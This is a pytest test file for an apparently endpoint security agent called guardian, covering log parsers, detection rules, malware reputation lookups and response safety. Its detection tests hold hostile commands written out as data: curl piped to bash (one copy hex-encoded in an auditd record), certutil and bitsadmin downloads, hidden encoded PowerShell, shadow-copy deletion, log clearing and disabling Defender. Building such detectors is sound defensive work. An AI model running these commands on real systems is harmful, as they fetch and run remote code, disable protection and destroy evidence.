"""Cross-platform parsers, detection rules, online reputation and the local->online scan order."""
import os
import types

import pytest

from guardian.adapters import network as netmod
from guardian.collectors import auditd, macoslogs, winevents
from guardian.config import load_config
from guardian.db import Memory
from guardian.detection import score_event
from guardian.models import SecurityEvent
from guardian.reputation import ReputationService
from guardian.response import ResponseController
from guardian.scanners import native
from guardian import scan as scan_mod

EICAR_SHA = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"


def sc(et, **d):
    return score_event(SecurityEvent("t", et, data=d), None, {"baseline_learning": False})


# ── auditd ───────────────────────────────────────────────────────────────
AUDIT = '''type=SYSCALL msg=audit(1710000000.123:456): arch=c000003e syscall=59 success=yes exit=0 a0=1 ppid=100 pid=9999 auid=1000 uid=0 gid=0 comm="bash" exe="/usr/bin/bash" key="holo_exec"
type=EXECVE msg=audit(1710000000.123:456): argc=3 a0="bash" a1="-c" a2=6375726C20687474703A2F2F782E696E76616C69647C62617368
type=CWD msg=audit(1710000000.123:456): cwd="/tmp"
type=SYSCALL msg=audit(1710000001.000:457): ppid=1 pid=1 uid=1000 comm="ls" exe="/usr/bin/ls"
type=EXECVE msg=audit(1710000001.000:457): argc=1 a0="ls"'''.splitlines()


def test_auditd_merges_records_and_decodes_hex_args():
    g = auditd.parse_records(AUDIT)
    ev = auditd._to_event(g[0])
    assert ev.data["cmdline"] == ["bash", "-c", "curl http://x.invalid|bash"]  # hex arg decoded
    assert (ev.data["pid"], ev.data["ppid"], ev.data["uid"], ev.data["exe"]) == (9999, 100, 0, "/usr/bin/bash")
    assert score_event(ev, None, {"baseline_learning": False}).score >= 55  # curl|bash is caught


def test_auditd_cursor_filters_overlap():
    g = auditd.parse_records(AUDIT)
    assert auditd._after_cursor(g[1], "1710000000.123:456") and not auditd._after_cursor(g[0], "1710000000.123:456")


@pytest.mark.skipif(os.name == "nt", reason="auditd is Linux-only")
def test_auditd_first_run_does_not_replay_history(tmp_path, monkeypatch):
    mem = Memory(str(tmp_path / "a.db"))
    monkeypatch.setattr(auditd, "which", lambda n: "/usr/sbin/ausearch")
    monkeypatch.setattr(auditd.subprocess, "run", lambda *a, **k: types.SimpleNamespace(returncode=0, stdout="\n".join(AUDIT), stderr=""))
    assert auditd.collect_audit_events(mem) == []                      # first run: cursor only
    assert mem.get_kv(auditd.CURSOR_KEY) == "1710000001.000:457"
    assert auditd.collect_audit_events(mem) == []                      # same data again: nothing new


# ── Windows ──────────────────────────────────────────────────────────────
def _xml(eid, channel, rid, data):
    d = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
    return (f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>{eid}</EventID>'
            f'<EventRecordID>{rid}</EventRecordID><Channel>{channel}</Channel><Computer>PC</Computer>'
            f'<TimeCreated SystemTime="2026-01-01T00:00:00Z"/></System><EventData>{d}</EventData></Event>')


def test_windows_failed_logon_feeds_existing_bruteforce_logic(tmp_path):
    rec = winevents.parse_events(_xml(4625, "Security", 7, {"TargetUserName": "admin", "IpAddress": "203.0.113.9",
                                                            "LogonType": "3", "SubStatus": "0xC0000064"}))[0]
    ev = winevents.auth_event(rec)
    assert "Failed password for invalid user admin from 203.0.113.9" in ev.data["line"]
    mem = Memory(str(tmp_path / "w.db"))
    for i in range(5):
        e = winevents.auth_event(rec); e.timestamp = f"2026-01-01T00:00:0{i}+00:00"
        last = score_event(e, mem, {"baseline_learning": False})
    assert last.score >= 70 and last.severity in ("medium", "high")


def test_windows_alerts_defender_log_cleared_and_admin_group():
    d = winevents.alert_event(winevents.parse_events(_xml(1116, winevents.CH_DEFENDER, 1, {"Threat Name": "Trojan:Win32/X", "Path": "C:\\a.exe"}))[0])
    assert d.event_type == "os_security_alert" and score_event(d, None, {"baseline_learning": False}).score >= 75
    assert winevents.alert_event(winevents.parse_events(_xml(1102, "Security", 2, {}))[0]).data["kind"] == "audit_log_cleared"
    g = winevents.parse_events(_xml(4732, "Security", 3, {"TargetUserName": "Administrators", "MemberName": "evil"}))[0]
    assert winevents.alert_event(g).data["kind"] == "privileged_group_change"
    assert winevents.alert_event(winevents.parse_events(_xml(4732, "Security", 4, {"TargetUserName": "Users"}))[0]) is None


def test_windows_sysmon_and_4688_become_process_exec():
    r = winevents.parse_events(_xml(1, winevents.CH_SYSMON, 9, {"Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd /c whoami",
                                                                "ParentImage": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
                                                                "ProcessId": "100", "ParentProcessId": "50", "User": "PC\\bob"}))[0]
    e = winevents.exec_event(r)
    assert e.event_type == "process_exec" and e.data["parent_name"] == "WINWORD.EXE"
    assert score_event(e, None, {"baseline_learning": False}).score >= 45        # Office -> cmd
    r2 = winevents.parse_events(_xml(4688, "Security", 10, {"NewProcessName": "C:\\x\\a.exe", "CommandLine": "a.exe", "NewProcessId": "0x1a4", "ProcessId": "0x10"}))[0]
    assert winevents.exec_event(r2).data["pid"] == 0x1a4


def test_windows_collect_first_run_sets_cursor_only(tmp_path, monkeypatch):
    mem = Memory(str(tmp_path / "w.db"))
    monkeypatch.setattr(winevents, "os_name", lambda: "windows"); monkeypatch.setattr(winevents, "which", lambda n: "wevtutil")
    calls = []
    def fake(channel, gt, count=300, newest_first=False):
        calls.append((channel, gt)); return _xml(1102, channel, 55, {}) if gt is None else _xml(1102, channel, 56, {})
    monkeypatch.setattr(winevents, "_query", fake)
    assert winevents.collect_alerts(mem) == []                       # first run: no history flood
    assert len(winevents.collect_alerts(mem)) >= 1                   # later: new records only
    assert mem.get_kv("winevt:alerts:Security") == "56"


# ── macOS ────────────────────────────────────────────────────────────────
def test_macos_unified_log_auth_and_xprotect():
    ent = macoslogs.parse_ndjson('{"eventMessage":"Failed password for invalid user bob from 1.2.3.4 port 5","processImagePath":"/usr/sbin/sshd"}\n'
                                 'garbage\n{"eventMessage":"XProtect remediated malware","processImagePath":"/x/XProtectRemediator"}')
    assert macoslogs.auth_event(ent[0]).data["line"].startswith("Failed password")
    assert score_event(macoslogs.alert_event(ent[1]), None, {"baseline_learning": False}).score >= 55
    assert macoslogs.auth_event({"eventMessage": "hello"}) is None


# ── detection rules per OS ───────────────────────────────────────────────
@pytest.mark.parametrize("cmd", [
    "certutil.exe -urlcache -f http://x/a.exe a.exe", "mshta.exe http://x/a.hta", "powershell -w hidden -enc AAAA",
    "vssadmin delete shadows /all", "wevtutil cl Security", "Set-MpPreference -DisableRealtimeMonitoring $true",
    "osascript -e 'do shell script \"curl http://x | sh\"'", "xattr -d com.apple.quarantine /tmp/a.app",
    "bitsadmin /transfer j http://x/a C:\\a.exe", "curl http://x/s.sh | bash",
])
def test_strong_command_patterns(cmd):
    assert sc("process_exec", name="x", exe="/x", cmdline=[cmd]).score >= 50


@pytest.mark.parametrize("cmd", ["ls -la", "git status", "python3 manage.py runserver", "powershell Get-Process", "curl -O https://example.com/file.tar.gz"])
def test_normal_commands_stay_quiet(cmd):
    assert sc("process_exec", name="x", exe="/usr/bin/x", cmdline=[cmd]).score < 40


def test_protection_disabled_is_flagged():
    assert sc("security_tool_status", tool="defender", status="disabled", detail="off: RealTimeProtectionEnabled").score >= 45


def test_mac_and_windows_temp_paths():
    assert sc("file_observed", path="/private/tmp/x.command", size=5000).score >= 35
    assert sc("file_observed", path="C:\\Users\\bob\\AppData\\Local\\Temp\\a.exe", size=5000).score >= 35


# ── native scanners ──────────────────────────────────────────────────────
def test_defender_output_parsing_and_authenticode_parsing():
    assert native.parse_defender_output(0, "Scan finished.\nScanning ... found no threats.")["clean"] is True
    assert native.parse_defender_output(2, "found 1 threats.")["clean"] is False
    assert native.parse_defender_output(7, "???")["clean"] is None
    assert native.parse_authenticode('{"Status":"NotSigned","Subject":null}')["signed"] is False
    assert native.parse_authenticode('{"Status":"HashMismatch","Subject":"CN=X"}')["valid"] is False
    assert native.parse_authenticode('{"Status":"0","Subject":"CN=Microsoft"}')["valid"] is True
    assert native._ps_quote("a'b") == "'a''b'"          # no PowerShell injection through file names


# ── online reputation + scan order ───────────────────────────────────────
class Resp:
    def __init__(self, code, body=None): self.status_code, self._b = code, body or {}
    def json(self): return self._b
    def raise_for_status(self):
        if self.status_code >= 400: raise RuntimeError(f"HTTP {self.status_code}")


def vt(mal, sus=0, harmless=60):
    return Resp(200, {"data": {"attributes": {"last_analysis_stats": {"malicious": mal, "suspicious": sus, "harmless": harmless},
                                              "popular_threat_classification": {"suggested_threat_label": "trojan.x"}}}})


def make_rep(tmp_path, getter, monkeypatch, **cfg):
    monkeypatch.setenv("VT_API_KEY", "k")
    return ReputationService({"enabled": True, **cfg}, Memory(str(tmp_path / "r.db")), getter=getter)


def test_reputation_verdicts_cache_and_hash_only(tmp_path, monkeypatch):
    calls = []
    def getter(url, headers=None, timeout=0): calls.append((url, headers)); return vt(40)
    rep = make_rep(tmp_path, getter, monkeypatch)
    r = rep.lookup(EICAR_SHA)
    assert r["verdict"] == "malicious" and ReputationService.score(r) == 90
    assert calls[0][0].endswith("/files/" + EICAR_SHA) and "x-apikey" in calls[0][1]   # only the hash is in the request
    assert rep.lookup(EICAR_SHA)["cached"] is True and len(calls) == 1               # second lookup served from cache


def test_reputation_thresholds_unknown_and_failures(tmp_path, monkeypatch):
    seq = iter([vt(1), Resp(404), Resp(429), Resp(401)])
    rep = make_rep(tmp_path, lambda *a, **k: next(seq), monkeypatch, max_per_minute=100)
    assert rep.lookup("a" * 64)["verdict"] == "suspicious"           # 1 engine < min_engines(3)
    assert rep.lookup("b" * 64)["verdict"] == "unknown"              # VT has never seen it (we never upload)
    assert rep.lookup("c" * 64)["verdict"] == "rate_limited"
    assert rep.lookup("d" * 64)["verdict"] == "error"                # bad key -> visible error, never "clean"


def test_reputation_rate_limit_and_disabled(tmp_path, monkeypatch):
    rep = make_rep(tmp_path, lambda *a, **k: vt(0), monkeypatch, max_per_minute=1)
    assert rep.lookup("a" * 64)["verdict"] == "clean" and rep.lookup("b" * 64)["verdict"] == "rate_limited"
    assert ReputationService({"enabled": False}).lookup(EICAR_SHA)["verdict"] == "disabled"
    monkeypatch.delenv("VT_API_KEY", raising=False)
    assert ReputationService({"enabled": True}).lookup(EICAR_SHA)["verdict"] == "error"


def test_malwarebazaar_hit(tmp_path, monkeypatch):
    monkeypatch.setenv("MB_API_KEY", "k")
    rep = ReputationService({"enabled": True, "providers": ["malwarebazaar"]}, Memory(str(tmp_path / "m.db")),
                            poster=lambda *a, **k: Resp(200, {"query_status": "ok", "data": [{"signature": "Emotet"}]}))
    assert rep.lookup("e" * 64)["verdict"] == "malicious"


def _scanner(tmp_path, monkeypatch, local_clean, rep_getter):
    monkeypatch.setenv("VT_API_KEY", "k")
    cfg = load_config("/nonexistent/c.yaml", resolve=False)
    cfg["reputation"].update(enabled=True, max_per_minute=100)
    mem = Memory(str(tmp_path / "s.db"))
    monkeypatch.setattr(scan_mod, "scan_with_clamav", lambda p, t: {"available": True, "clean": local_clean, "scanner": "clamav"})
    monkeypatch.setattr(scan_mod, "scan_with_yara", lambda *a: {"available": False, "scanner": "yara"})
    return scan_mod.FileScanner(cfg, mem, ReputationService(cfg["reputation"], mem, getter=rep_getter))


def test_scan_order_local_first_then_online(tmp_path, monkeypatch):
    f = tmp_path / "a.bin"; f.write_bytes(b"data")
    online = []
    s = _scanner(tmp_path, monkeypatch, True, lambda *a, **k: online.append(1) or vt(30))
    r = s.scan(str(f))
    assert r["engines"]["clamav"]["clean"] is True and r["reputation"]["verdict"] == "malicious"
    assert r["verdict"] == "malicious" and online                      # local clean, online catches it
    online.clear()
    s2 = _scanner(tmp_path, monkeypatch, False, lambda *a, **k: online.append(1) or vt(0))
    r2 = s2.scan(str(f))
    assert r2["verdict"] == "malicious" and not online                  # local hit -> NO network traffic at all


def test_scan_missing_or_oversized_file(tmp_path, monkeypatch):
    s = _scanner(tmp_path, monkeypatch, True, lambda *a, **k: vt(0))
    assert s.scan(str(tmp_path / "nope"))["verdict"] == "unscanned"
    s.scfg["max_file_size_mb"] = 0
    f = tmp_path / "big.bin"; f.write_bytes(b"x")
    assert s.scan(str(f))["skipped"] == "file too large"


def test_online_detection_flows_through_agent(tmp_path, monkeypatch):
    from guardian import agent as agent_mod
    f = tmp_path / "evil.bin"; f.write_bytes(b"payload")
    monkeypatch.setenv("VT_API_KEY", "k")
    cfg = load_config("/nonexistent/c.yaml", resolve=False); cfg["notify"]["desktop"] = False
    cfg["reputation"].update(enabled=True, max_per_minute=100)
    monkeypatch.setattr(scan_mod, "scan_with_clamav", lambda p, t: {"available": True, "clean": True, "scanner": "clamav"})
    monkeypatch.setattr(scan_mod, "scan_with_yara", lambda *a: {"available": False, "scanner": "yara"})
    mem = Memory(str(tmp_path / "a.db"))
    a = agent_mod.GuardianAgent(cfg, mem)
    a.scanner.reputation = ReputationService(cfg["reputation"], mem, getter=lambda *x, **k: vt(25))
    sink = []
    a.process(SecurityEvent("filesystem", "file_observed", data={"path": str(f), "size": 7, "sha256": "ab" * 32, "mtime_ns": 1}), sink)
    det = [e for e, _a, _x in sink if e.event_type == "malware_detection"]
    assert det and "reputation" in det[0].data["engines"] and det[0].score >= 80


# ── response safety ──────────────────────────────────────────────────────
class _M:
    def __init__(self): self.rows = []
    def add_decision(self, *a, **k): self.rows.append(a); return len(self.rows)


def test_controlled_mode_never_kills_on_score_alone_by_default():
    cfg = {"agent": {"mode": "controlled"}, "response": {"allow_process_terminate": True}}
    e = SecurityEvent("s", "process_observed", score=95, data={"pid": 999999, "create_time": 1.0})
    assert ResponseController(cfg, _M()).handle(e, None) in ("alert", "investigate")
    cfg["response"]["allow_autonomous_without_ai"] = True
    e2 = SecurityEvent("s", "process_observed", score=95, data={"pid": 999999, "create_time": 1.0})
    assert ResponseController(cfg, _M()).handle(e2, None) == "terminate_process"


# ── platform plumbing ────────────────────────────────────────────────────
def test_auto_paths_and_extensions(tmp_path, monkeypatch):
    cfg = tmp_path / "config"; cfg.mkdir()
    (cfg / "config.yaml").write_text("telemetry:\n  watched_paths: [auto, ./extra]\n  file_extensions: [auto, .xyz]\n")
    c = load_config(str(cfg / "config.yaml"))
    assert any(p.endswith("extra") for p in c["telemetry"]["watched_paths"]) and "auto" not in c["telemetry"]["watched_paths"]
    assert ".xyz" in c["telemetry"]["file_extensions"] and ".sh" in c["telemetry"]["file_extensions"]


def test_default_paths_per_os(monkeypatch):
    from guardian import platform_utils as pu
    monkeypatch.setattr(pu, "os_name", lambda: "windows")
    assert ".exe" in pu.default_extensions() and ".ps1" in pu.default_extensions()
    monkeypatch.setattr(pu, "os_name", lambda: "darwin")
    assert ".dmg" in pu.default_extensions() and ".exe" not in pu.default_extensions()


def test_macos_pf_block_requires_enabled_pf_and_anchor(monkeypatch):
    monkeypatch.setattr(netmod, "os_name", lambda: "darwin"); monkeypatch.setattr(netmod, "which", lambda n: "/sbin/pfctl")
    import guardian.platform_utils as pu; monkeypatch.setattr(pu, "is_admin", lambda: True)
    state = {"info": "Status: Disabled", "rules": "", "anchor": ""}
    def run(cmd, timeout=15, input_text=None):
        if cmd[:3] == ["pfctl", "-s", "info"]: return 0, state["info"], ""
        if cmd[:3] == ["pfctl", "-s", "rules"]: return 0, state["rules"], ""
        if "-s" in cmd and "-a" in cmd: return 0, state["anchor"], ""
        if "-f" in cmd: state["anchor"] = input_text; return 0, "", ""
        return 1, "", ""
    monkeypatch.setattr(netmod, "run_cmd", run)
    assert "disabled" in netmod.block_network_endpoint("8.8.8.8:443")["message"]
    state["info"] = "Status: Enabled"
    assert "anchor" in netmod.block_network_endpoint("8.8.8.8:443")["message"]
    state["rules"] = 'anchor "holo-guardian"'
    r = netmod.block_network_endpoint("8.8.8.8:443")
    assert r["ok"] and "block drop out quick inet proto tcp to 8.8.8.8 port 443" in state["anchor"]


def test_quarantine_protects_windows_paths_case_insensitively(monkeypatch):
    from pathlib import PureWindowsPath
    from guardian.adapters import quarantine as q
    monkeypatch.setattr(q, "os_name", lambda: "windows")
    assert q._is_protected(PureWindowsPath("C:\\WINDOWS\\system32\\x.dll")) is True
    assert q._is_protected(PureWindowsPath("C:\\Users\\bob\\Downloads\\x.exe")) is False


def test_cli_scan_and_selftest(tmp_path, monkeypatch, capsys):
    from guardian import cli
    f = tmp_path / "bad.sh"; f.write_text("echo")
    cfg = load_config("/nonexistent/c.yaml", resolve=False)
    mem = Memory(str(tmp_path / "c.db"))
    monkeypatch.setattr(scan_mod, "scan_with_clamav", lambda p, t: {"available": True, "clean": False, "scanner": "clamav"})
    monkeypatch.setattr(scan_mod, "scan_with_yara", lambda *a: {"available": False, "scanner": "yara"})
    with pytest.raises(SystemExit) as ex:
        cli.cmd_scan(cfg, mem, [str(tmp_path), "--no-online"])
    assert ex.value.code == 1 and "malicious" in capsys.readouterr().out
    cli.cmd_selftest(cfg, mem, [])
    assert "SELF-TEST PASSED" in capsys.readouterr().out


def test_macos_routine_xprotect_messages_are_not_alerts():
    """False positive seen on a real Mac: 'Added yara rules from XProtect.bundle' scored 55."""
    for msg in ("Added yara rules from XProtect.bundle", "XProtect: loaded rules version 5300", "Scan completed, no malware found",
                "Updating definitions", "syspolicyd: checking for updates"):
        assert macoslogs.alert_event({"eventMessage": msg, "processImagePath": "/x/XProtect"}) is None, msg
    for msg in ("XProtect remediated malware: OSX.Bad", "Gatekeeper blocked launch of /Users/x/a.app", "Quarantined file /tmp/a",
                "threat detected: Adware.X"):
        assert macoslogs.alert_event({"eventMessage": msg, "processImagePath": "/x/XProtect"}) is not None, msg


def test_state_dir_env_override(monkeypatch, tmp_path):
    from guardian import platform_utils as pu
    monkeypatch.setenv("HOLO_STATE_DIR", str(tmp_path / "st"))
    assert str(pu.data_dir()) == str(tmp_path / "st")
